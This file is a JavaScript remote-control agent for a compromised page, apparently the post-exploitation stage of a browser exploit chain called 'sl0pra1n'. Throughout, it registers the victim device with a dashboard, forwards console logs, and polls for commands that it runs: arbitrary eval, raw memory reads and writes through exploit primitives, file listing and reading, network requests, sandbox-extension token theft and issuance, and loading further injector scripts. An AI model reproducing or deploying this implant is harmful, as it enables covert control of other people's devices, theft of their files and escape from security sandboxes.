/* sl0-agent.js -- remote-control agent for a held sl0pra1n chain page.
 *
 * Loaded by sl0web.py: the patched /tools/halfboard_inject.js appends a loader
 * that adds this script AFTER the chain reaches QEND and halfboard_inject.js
 * has installed window.__halfHost.  Nothing here runs while the exploit is in
 * flight, so the chain's allocation/timing profile is untouched.
 *
 * The agent registers the device with the dashboard, long-polls for tool
 * commands, executes them against window.__halfHost / window.sys in the held
 * page's global scope, and posts the JSON-safe result back.
 */
(function () {
  "use strict";
  if (window.top !== window) return;
  if (window.__sl0Agent) return;

  var VERSION = 1;
  var REG_URL = "/sl0/api/agent/register";
  var POLL_URL = "/sl0/api/agent/poll";
  var RES_URL = "/sl0/api/agent/result";
  var BEAT_URL = "/sl0/api/agent/heartbeat";
  var LOG_URL = "/sl0/api/agent/log";

  function getTag() {
    try {
      var u = new URLSearchParams(location.search || "").get("u");
      if (u && /^[A-Za-z0-9_.-]{1,64}$/.test(u)) return u;
    } catch (e) {}
    return "";
  }
  function getDeviceId() {
    var id = "";
    try { id = localStorage.getItem("sl0.device.id") || ""; } catch (e) {}
    if (!/^[A-Za-z0-9_.-]{6,64}$/.test(id)) {
      var rnd = "";
      try {
        var b = new Uint8Array(6);
        (window.crypto || window.msCrypto).getRandomValues(b);
        for (var i = 0; i < b.length; i++) rnd += ("0" + b[i].toString(16)).slice(-2);
      } catch (e) {
        rnd = Math.floor(Math.random() * 1e12).toString(36);
      }
      id = "d-" + rnd;
      try { localStorage.setItem("sl0.device.id", id); } catch (e2) {}
    }
    return id;
  }

  var DEV_ID = getDeviceId();
  var TAG = getTag();
  window.__sl0Agent = { id: DEV_ID, tag: TAG, version: VERSION, ts: Date.now() };

  /* ---------------------------------------------------------- JSON safety */
  function jsonSafe(v, depth, seen) {
    depth = depth || 0;
    seen = seen || [];
    var t = typeof v;
    if (v === null) return null;
    if (t === "undefined") return { "__undefined": true };
    if (t === "bigint") return "0x" + v.toString(16);
    if (t === "number") return isFinite(v) ? v : String(v);
    if (t === "string" || t === "boolean") return v;
    if (t === "symbol") return String(v);
    if (t === "function") return "[Function " + (v.name || "anonymous") + "]";
    if (v instanceof Error) {
      return { "__error": true, name: v.name, message: v.message, stack: String(v.stack || "").slice(0, 4000) };
    }
    try {
      var tag = Object.prototype.toString.call(v);
      if (tag === "[object ArrayBuffer]") {
        var u0 = new Uint8Array(v, 0, Math.min(v.byteLength, 64));
        var h0 = "";
        for (var i0 = 0; i0 < u0.length; i0++) h0 += ("0" + u0[i0].toString(16)).slice(-2);
        return { "__arraybuffer": true, byteLength: v.byteLength, hexHead: h0 };
      }
      if (ArrayBuffer.isView(v)) {
        var u1 = new Uint8Array(v.buffer, v.byteOffset || 0, Math.min(v.byteLength, 64));
        var h1 = "";
        for (var i1 = 0; i1 < u1.length; i1++) h1 += ("0" + u1[i1].toString(16)).slice(-2);
        return { "__typedarray": tag, byteLength: v.byteLength, hexHead: h1 };
      }
      if (typeof Node !== "undefined" && v instanceof Node) {
        if (v.nodeType === 1) return "[Element " + v.tagName.toLowerCase() + (v.id ? "#" + v.id : "") + "]";
        return "[Node type=" + v.nodeType + "]";
      }
      if (typeof Window !== "undefined" && v instanceof Window) return "[Window]";
    } catch (e0) {}
    if (depth >= 6) return "[depth-limit]";
    if (seen.indexOf(v) >= 0) return "[circular]";
    seen.push(v);
    try {
      if (Object.prototype.toString.call(v) === "[object Array]") {
        var outArr = [];
        var n = Math.min(v.length, 2000);
        for (var i = 0; i < n; i++) {
          try { outArr.push(jsonSafe(v[i], depth + 1, seen)); }
          catch (e1) { outArr.push("[unreadable]"); }
        }
        if (v.length > n) outArr.push("[... " + (v.length - n) + " more]");
        return outArr;
      }
      if (typeof Map !== "undefined" && v instanceof Map) {
        var mo = {};
        var mi = 0;
        v.forEach(function (val, key) {
          if (mi++ < 200) mo[String(key)] = jsonSafe(val, depth + 1, seen);
        });
        return { "__map": true, entries: mo, size: v.size };
      }
      if (typeof Set !== "undefined" && v instanceof Set) {
        var so = [];
        v.forEach(function (val) { if (so.length < 200) so.push(jsonSafe(val, depth + 1, seen)); });
        return { "__set": true, values: so, size: v.size };
      }
      var out = {};
      var keys = Object.keys(v);
      var kn = Math.min(keys.length, 300);
      for (var k = 0; k < kn; k++) {
        var key = keys[k];
        try {
          var val = v[key];
          if (typeof val === "function" && /^[a-z]+$/.test(val.name || "")) {
            out[key] = "[Function]";
          } else {
            out[key] = jsonSafe(val, depth + 1, seen);
          }
        } catch (e2) {
          out[key] = "[unreadable]";
        }
      }
      if (keys.length > kn) out.__more = keys.length - kn;
      return out;
    } catch (e3) {
      return "[unserializable: " + String(e3 && e3.message || e3) + "]";
    } finally {
      seen.pop();
    }
  }

  /* ------------------------------------------------------------- helpers */
  function sleep(ms) {
    return new Promise(function (resolve) { setTimeout(resolve, ms); });
  }
  function nowMs() {
    try { return (window.performance && performance.now) ? performance.now() : Date.now(); }
    catch (e) { return Date.now(); }
  }
  function sysObj() {
    try { return window.sys || window.NCSYS || null; } catch (e) { return null; }
  }
  function host() {
    var H = null;
    try { H = window.__sl0Host || window.__halfHost || null; } catch (e) {}
    if (!H) throw new Error("window.__halfHost is not installed on this page");
    return H;
  }
  function postJSON(url, obj, tries) {
    tries = tries || 1;
    var body = JSON.stringify(obj);
    var attempt = 0;
    function once() {
      attempt++;
      return fetch(url, {
        method: "POST",
        cache: "no-store",
        headers: { "content-type": "application/json" },
        body: body,
        keepalive: body.length < 60000
      }).then(function (r) {
        if (!r.ok) throw new Error("HTTP " + r.status);
        return r.json();
      }).catch(function (e) {
        if (attempt < tries) {
          return sleep(400 * attempt).then(once);
        }
        throw e;
      });
    }
    return once();
  }
  function fetchTimeout(url, opts, ms) {
    opts = opts || {};
    if (typeof AbortController === "undefined") return fetch(url, opts);
    var ac = new AbortController();
    var timer = setTimeout(function () { try { ac.abort(); } catch (e) {} }, ms);
    var o = {};
    for (var k in opts) if (Object.prototype.hasOwnProperty.call(opts, k)) o[k] = opts[k];
    o.signal = ac.signal;
    return fetch(url, o).then(function (r) {
      clearTimeout(timer);
      return r;
    }, function (e) {
      clearTimeout(timer);
      throw e;
    });
  }

  /* --------------------------------------------------- in-page log channel */
  var logQueue = [], logTimer = null, logSending = false;
  function fmtArg(a) {
    try {
      if (typeof a === "string") return a;
      if (a instanceof Error) return (a.stack || a.message || String(a));
      if (typeof a === "bigint") return "0x" + a.toString(16);
      if (typeof a === "undefined") return "undefined";
      if (typeof a === "function") return "[Function " + (a.name || "anonymous") + "]";
      return JSON.stringify(jsonSafe(a));
    } catch (e) {
      try { return String(a); } catch (e2) { return "[unprintable]"; }
    }
  }
  function sendLog(level, src, msg) {
    try {
      msg = String(msg == null ? "" : msg);
      if (!msg) return;
      if (msg.length > 12000) msg = msg.slice(0, 12000) + "…";
      logQueue.push({ ts: Date.now(), level: String(level || "info").slice(0, 16),
                      src: String(src || "console").slice(0, 24), msg: msg });
      if (logQueue.length > 600) logQueue.splice(0, logQueue.length - 600);
      if (!logTimer) logTimer = setTimeout(flushLogs, 300);
    } catch (e) {}
  }
  function flushLogs() {
    logTimer = null;
    if (!logQueue.length) return;
    if (logSending) { logTimer = setTimeout(flushLogs, 400); return; }
    var batch = logQueue.splice(0, 120);
    logSending = true;
    postJSON(LOG_URL, { id: DEV_ID, tag: TAG, entries: batch }, 1).then(function () {
      logSending = false;
      if (logQueue.length && !logTimer) logTimer = setTimeout(flushLogs, 200);
    }, function () {
      logSending = false;
      try { logQueue = batch.concat(logQueue).slice(-600); } catch (e) {}
      logTimer = setTimeout(flushLogs, 2000);
    });
  }
  function hookConsole() {
    if (window.__sl0ConsoleHooked) return;
    window.__sl0ConsoleHooked = 1;
    var methods = ["log", "info", "warn", "error", "debug"];
    for (var i = 0; i < methods.length; i++) {
      (function (m) {
        var orig = console[m];
        if (typeof orig !== "function") return;
        console[m] = function () {
          try {
            var parts = [];
            for (var k = 0; k < arguments.length; k++) parts.push(fmtArg(arguments[k]));
            sendLog(m === "warn" ? "warn" : (m === "error" ? "error" : (m === "debug" ? "debug" : "info")), "console", parts.join(" "));
          } catch (e) {}
          return orig.apply(console, arguments);
        };
      })(methods[i]);
    }
    try {
      window.addEventListener("error", function (e) {
        sendLog("error", "js", "[window.onerror] " + (e.message || "") + " @ " + (e.filename || "") + ":" + (e.lineno || 0) + ":" + (e.colno || 0) + (e.error && e.error.stack ? "\n" + e.error.stack : ""));
      });
      window.addEventListener("unhandledrejection", function (e) {
        var r = e.reason;
        sendLog("error", "js", "[unhandledrejection] " + ((r && (r.stack || r.message)) || String(r)));
      });
    } catch (e2) {}
    sendLog("info", "agent", "console hook installed (agent v" + VERSION + ")");
  }
  function pushInitialChainLog() {
    var H = hostOrNull();
    if (!H) return;
    try {
      if (typeof H.getChainLog === "function") {
        var cl = H.getChainLog();
        var lines = (cl && cl.lines) || [];
        var start = Math.max(0, lines.length - 250);
        for (var i = start; i < lines.length; i++) sendLog("info", "chain", lines[i]);
        var panel = (cl && cl.panel) || "";
        if (panel) {
          var pl = panel.split(/\r?\n/);
          var p0 = Math.max(0, pl.length - 160);
          for (var j = p0; j < pl.length; j++) if (pl[j]) sendLog("info", "panel", pl[j]);
        }
        sendLog("info", "agent", "initial chain log pushed (" + lines.length + " lines)");
      } else {
        sendLog("info", "agent", "agent loaded on " + String(location.href || ""));
      }
    } catch (e) {
      sendLog("warn", "agent", "initial chain log failed: " + String(e && e.message || e));
    }
  }

  function collectExtras() {
    var S = sysObj();
    var auto = null;
    try { auto = window.__ncSysExtrasAuto || null; } catch (e) {}
    var b2Ok = null, cipcOk = null;
    try { if (S && S.b2 && typeof S.b2.gates === "function"){ var g = S.b2.gates(); b2Ok = !!(g && g.ok === true); } } catch (e1) {}
    try { if (S && S.coreipc && typeof S.coreipc.gates === "function"){ var cg = S.coreipc.gates(); cipcOk = !!(cg && cg.ok === true); } } catch (e2) {}
    return {
      sysExtrasAuto: jsonSafe(auto),
      sysExtrasB2: !!(S && S.b2),
      sysExtrasB2Ok: b2Ok,
      sysExtrasCoreipc: !!(S && S.coreipc),
      sysExtrasCoreipcOk: cipcOk,
      sysExtrasLoading: !!window.__ncSysExtrasLoading,
      halfboard: !!hostOrNull(),
      halfboardMounted: !!window.__halfFrame,
      halfboardAutoShown: !!window.__halfAutoShown,
      filebrowser: !!(window.__ncLoadBrowser || window.__ncFbBoot || window.__fbFrame),
      filebrowserMounted: !!window.__fbFrame,
      ncGlue: !!window.__ncBeacon,
      agentVersion: VERSION
    };
  }
  function hostOrNull() {
    try { return window.__halfHost || window.__sl0Host || null; } catch (e) { return null; }
  }

  function buildRegistration() {
    var H = hostOrNull();
    var info = null, status = null, caps = null;
    if (H) {
      try { info = H.getDeviceInfo(); } catch (e1) {}
      try { status = H.getStatus(); } catch (e2) {}
      try { caps = H.getCapabilities(); } catch (e3) {}
    }
    return {
      id: DEV_ID,
      tag: TAG,
      ts: Date.now(),
      ua: String(navigator.userAgent || ""),
      page: {
        href: String(location.href || ""),
        title: String(document.title || ""),
        origin: String(location.origin || ""),
        agent: "sl0web-" + VERSION
      },
      info: jsonSafe(info),
      status: jsonSafe(status),
      caps: jsonSafe(caps),
      extras: collectExtras()
    };
  }

  var lastRegSig = "";
  function register(force) {
    var payload;
    try { payload = buildRegistration(); } catch (e) { payload = { id: DEV_ID, tag: TAG, ts: Date.now() }; }
    var sig = JSON.stringify([payload.extras, payload.tag,
      payload.status && payload.status.complete,
      payload.status && payload.status.sysMethodCount]);
    if (!force && sig === lastRegSig) return Promise.resolve(null);
    lastRegSig = sig;
    return postJSON(REG_URL, payload, 4).catch(function () { lastRegSig = ""; return null; });
  }

  /* ------------------------------------------------------------- memory */
  function toBig(v) {
    if (typeof v === "bigint") return v;
    if (typeof v === "number") {
      if (!isFinite(v)) throw new Error("bad number");
      return BigInt(Math.trunc(v));
    }
    var s = String(v == null ? "" : v).trim();
    if (!s) throw new Error("empty integer");
    if (/^0x[0-9a-f]+$/i.test(s)) return BigInt(s);
    if (/^-?[0-9]+$/.test(s)) return BigInt(s);
    if (/^[0-9a-f]+$/i.test(s)) return BigInt("0x" + s);
    throw new Error("not an integer: " + s);
  }
  function readBytesAt(addr, len) {
    var a0 = toBig(addr);
    var n = Math.max(0, Math.min(Number(len) || 0, 8192));
    var R = null;
    try {
      if (typeof window.read64Any === "function") R = window.read64Any;
      else if (typeof window.__rr === "function") R = window.__rr;
      else if (typeof window.read64 === "function") R = window.read64;
    } catch (e) {}
    if (!R) throw new Error("no read64Any/__rr/read64 on this page");
    var out = [];
    var errors = [];
    var words = Math.ceil(n / 8);
    for (var i = 0; i < words; i++) {
      var a = a0 + BigInt(i * 8);
      var q;
      try { q = R(a); } catch (e1) { errors.push("0x" + a.toString(16) + ": " + String(e1 && e1.message || e1)); continue; }
      if (q == null) { errors.push("0x" + a.toString(16) + ": null"); continue; }
      try {
        var v = BigInt(q);
        for (var j = 0; j < 8; j++) out.push(Number((v >> BigInt(8 * j)) & 0xffn));
      } catch (e2) { errors.push("0x" + a.toString(16) + ": " + String(e2 && e2.message || e2)); }
    }
    var bytes = out.slice(0, n);
    var hex = "";
    for (var k = 0; k < bytes.length; k++) hex += ("0" + bytes[k].toString(16)).slice(-2);
    var txt = "";
    for (var m = 0; m < bytes.length && m < 1600; m++) {
      var b = bytes[m];
      txt += (b >= 32 && b < 127) ? String.fromCharCode(b) : ".";
    }
    return {
      ok: bytes.length > 0 || n === 0, addr: "0x" + a0.toString(16), len: n,
      bytes: bytes.length, hex: hex, ascii: txt, errors: errors
    };
  }

  /* -------------------------------------------------------------- eval */
  function evalAsync(code) {
    var src = "(async () => {\n" + code + "\n})()";
    var p;
    try {
      p = (0, eval)(src);
    } catch (e) {
      return Promise.reject(e);
    }
    return Promise.resolve(p).then(function (v) {
      var t = typeof v;
      return { ok: true, value: jsonSafe(v), valueType: t,
               valueString: (v === undefined) ? "undefined" : (t === "bigint" ? "0x" + v.toString(16) : (t === "string" ? v : null)) };
    });
  }

  /* --------------------------------------------------------- dispatcher */
  async function callSys(name, args) {
    var S = sysObj();
    if (!S || typeof S[name] !== "function") throw new Error("no sys method: " + name);
    var ar = Array.isArray(args) ? args : (args == null ? [] : [args]);
    return await S[name].apply(S, ar);
  }

  async function handle(type, a) {
    a = a || {};
    var H = null;
    var S = sysObj();
    switch (type) {
      case "ping":
        return { ok: true, ts: Date.now(), href: String(location.href || ""),
                 sys: !!S, halfHost: !!hostOrNull(), agent: VERSION };
      case "eval":
        return await evalAsync(String(a.js == null ? "" : a.js));
      case "status":
        return await host().getStatus();
      case "capabilities":
        return await host().getCapabilities();
      case "chainlog":
        return await host().getChainLog();
      case "deviceinfo":
        return await host().getDeviceInfo();
      case "targetflags":
        return await host().getTargetFlags();
      case "mem.read64":
        return await host().memRead(a.addr);
      case "mem.write64":
        return await host().memWrite(a.addr, a.value);
      case "mem.read":
        return readBytesAt(a.addr, a.len);
      case "mem.memmove":
        return await callSys("memmove", [a.dst, a.src, a.count]);
      case "mem.memset":
        return await callSys("memset", [a.dst, a.value, a.count]);
      case "mem.mmap":
        return await callSys(a.mode === "mapPage" ? "mapPage" : "mmap", [a.addr]);
      case "mem.munmap":
        return await callSys("munmap", [a.addr]);
      case "sys.help":
        return S && typeof S.help === "function" ? S.help() : { ok: false, e: "no-sys" };
      case "sys.call": {
        var name = String(a.name || "");
        if (!S || typeof S[name] !== "function") throw new Error("no sys method: " + name);
        if (name === "help" || name === "status" || name === "id") {
          return await S[name].apply(S, []);
        }
        var argv = Array.isArray(a.args) ? a.args : (a.args == null ? [] : [a.args]);
        return await S[name].apply(S, argv);
      }
      case "files.list":
        return await host().listFiles(a.path || "/");
      case "files.read":
        return await host().readFile(a.path || "", Number(a.maxBytes) || 65536);
      case "files.stat":
        return await callSys("stat64", [a.path]);
      case "files.lstat":
        return await callSys("lstat64", [a.path]);
      case "files.mounts":
        return await callSys("mounts", a.paths ? [a.paths] : []);
      case "files.statfs":
        return await callSys("statfs", [a.path || "/"]);
      case "net.fetch":
        return await host().netFetch(a.url || "");
      case "net.post":
        return await host().postUrl(a.url || "", a.body, a.contentType || "application/octet-stream", !!a.asHex);
      case "coreipc.status":
        return await host().coreipcStatus();
      case "coreipc.call":
        return await host().coreipcCall(a.method, a.args || []);
      case "coreipc.sys": {
        var c = S && S.coreipc;
        if (!c) throw new Error("window.sys.coreipc absent: inject sys_extras first");
        var m = String(a.method || "");
        if (typeof c[m] !== "function") throw new Error("no coreipc method: " + m);
        var cargs = Array.isArray(a.args) ? a.args : (a.args == null ? [] : [a.args]);
        return await c[m].apply(c, cargs);
      }
      case "sandbox.readTokens":
        return await host().readSandboxExtensionTokens(a.opts || {});
      case "sandbox.consume":
        return await host().consumeSandboxExtension(a.token, a.opts || {});
      case "sandbox.consumeGranted":
        return await host().consumeGrantedToken(a.index, a.opts || {});
      case "sandbox.issue":
        return await host().issueSandboxExtension(a.cls, a.path, a.flags, a.opts || {});
      case "sandbox.grant":
        return await host().grantSandboxExtension(a.paths || [], a.opts || {});
      case "tools.sysextras":
        return await host().injectSysExtras();
      case "tools.openFileBrowser":
        return await host().openFileBrowser();
      case "tools.openHalfboard": {
        if (typeof window.__ncOpenHalfboard === "function") {
          var ok = window.__ncOpenHalfboard();
          return { ok: !!ok, opened: !!ok };
        }
        return { ok: false, e: "no-halfboard-hook" };
      }
      case "tools.closeHalfboard": {
        if (typeof window.__ncCloseHalfboard === "function") {
          window.__ncCloseHalfboard();
          return { ok: true, closed: true };
        }
        return { ok: false, e: "no-halfboard-hook" };
      }
      case "tools.snapshot":
        return await host().snapshotPage();
      case "tools.loadInjector": {
        var map = {
          demo: "/tools/demo_inject.js",
          fb: "/tools/fb_inject.js",
          halfboard: "/tools/halfboard_inject.js",
          sysextras: "/tools/sys_extras_inject.js"
        };
        var url = map[String(a.name || "")];
        if (!url) throw new Error("unknown injector: " + a.name);
        var r = await fetch(url + "?v=" + Date.now(), { cache: "no-store" });
        if (!r.ok) throw new Error("fetch " + url + " -> HTTP " + r.status);
        var text = await r.text();
        var val = (0, eval)(text);
        if (val && typeof val.then === "function") val = await val;
        return { ok: true, name: a.name, injector: url,
                 value: val === undefined ? null : jsonSafe(val) };
      }
      default:
        throw new Error("unknown command type: " + type);
    }
  }

  async function execOne(cmd) {
    var t0 = nowMs();
    var ok = false, result = null, error = "";
    try {
      result = await handle(String(cmd.type || ""), cmd.args || {});
      ok = true;
    } catch (e) {
      error = String(e && (e.stack || e.message) || e);
    }
    var ms = Math.round(nowMs() - t0);
    var payload = {
      id: DEV_ID, tag: TAG, cid: cmd.cid, ok: ok,
      result: ok ? jsonSafe(result) : null,
      error: error, ms: ms
    };
    try { await postJSON(RES_URL, payload, 3); } catch (e2) {}
  }

  /* ------------------------------------------------------------- polling */
  async function pollLoop() {
    var backoff = 600;
    while (true) {
      try {
        var url = POLL_URL + "?id=" + encodeURIComponent(DEV_ID) +
          "&tag=" + encodeURIComponent(TAG) + "&wait=15";
        var r = await fetchTimeout(url, { cache: "no-store" }, 32000);
        if (!r.ok) throw new Error("HTTP " + r.status);
        var j = await r.json();
        backoff = 600;
        var cmds = (j && j.commands) || [];
        for (var i = 0; i < cmds.length; i++) await execOne(cmds[i]);
      } catch (e) {
        await sleep(backoff);
        backoff = Math.min(backoff * 2, 8000);
      }
    }
  }

  /* ---------------------------------------------------------------- boot */
  register(true).then(function () {
    hookConsole();
    pushInitialChainLog();
    setTimeout(function () { register(false); }, 1500);
    setTimeout(function () { register(false); }, 5000);
    setTimeout(function () { register(false); }, 12000);
    pollLoop();
  });
})();
